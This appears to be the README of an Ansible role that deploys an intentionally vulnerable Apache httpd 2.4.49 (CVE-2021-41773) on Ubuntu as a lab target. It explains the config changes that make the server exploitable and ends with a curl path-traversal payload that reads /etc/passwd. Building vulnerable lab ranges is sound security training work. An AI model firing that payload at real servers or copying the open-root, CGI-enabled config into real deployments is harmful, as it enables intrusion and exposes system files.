# deploy_native — Apache httpd 2.4.49 (CVE-2021-41773), native / no-Docker

An Ansible role that builds and runs the intentionally vulnerable **Apache
httpd 2.4.49** (CVE-2021-41773, path traversal / RCE) **natively** on an
Ubuntu 24.04 target host. This is the native equivalent of Vulhub's
`httpd/CVE-2021-41773` container — no Docker involved.

## Why build from source?

Ubuntu's `apt` only ships patched httpd builds, so the vulnerable 2.4.49
release must be compiled from the Apache source archive into
`/usr/local/apache2` (matching the Vulhub container layout). httpd itself is
built at 2.4.49; APR / APR-util are the system packages from apt (simpler, and
only httpd version matters for the CVE).

## What makes it exploitable

The role applies the exact Vulhub config recipe to
`/usr/local/apache2/conf/httpd.conf`:

1. Enable `mod_cgid` (`LoadModule cgid_module ...`)
2. Enable `mod_cgi` (`LoadModule cgi_module ...`)
3. `Include conf/extra/httpd-autoindex.conf`
4. Open the root `<Directory />` block: `AllowOverride none` +
   `Require all granted` (the default `Require all denied` is what normally
   blocks the traversal).

It also sets `Listen 8080` and installs a `apache-vuln.service` systemd unit
running `httpd -D FOREGROUND`.

## Layout

```
deploy_native/
├── README.md
├── inventory.ini.example
├── site.yml
└── roles/
    └── apache_cve_2021_41773/
        ├── defaults/main.yml
        ├── handlers/main.yml
        ├── tasks/main.yml
        └── templates/apache-vuln.service.j2
```

## Run

1. Copy the example inventory and fill in your target host / SSH key:

   ```bash
   cp deploy_native/inventory.ini.example deploy_native/inventory.ini
   # edit ansible_host / ansible_ssh_private_key_file
   ```

2. Syntax check (safe, no host contact):

   ```bash
   .venv/bin/ansible-playbook -i deploy_native/inventory.ini.example \
     deploy_native/site.yml --syntax-check
   ```

3. Deploy (operator step — runs against the live target):

   ```bash
   .venv/bin/ansible-playbook -i deploy_native/inventory.ini \
     deploy_native/site.yml
   ```

The target user `ubuntu` needs passwordless sudo (tasks use `become: true`).

## Verify the CVE after deploy

```bash
curl 'http://TARGET:8080/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd' --path-as-is
```

## Folding into castle-vm

This directory is deliberately structured as a standard Ansible role so it can
drop into castle-vm's `RoleBasedProvisioning/` with minimal change: move
`roles/apache_cve_2021_41773/` under the provisioning roles path and reference
it from the existing provisioning playbook (the `targets` group here maps to
whatever host group that framework provisions).
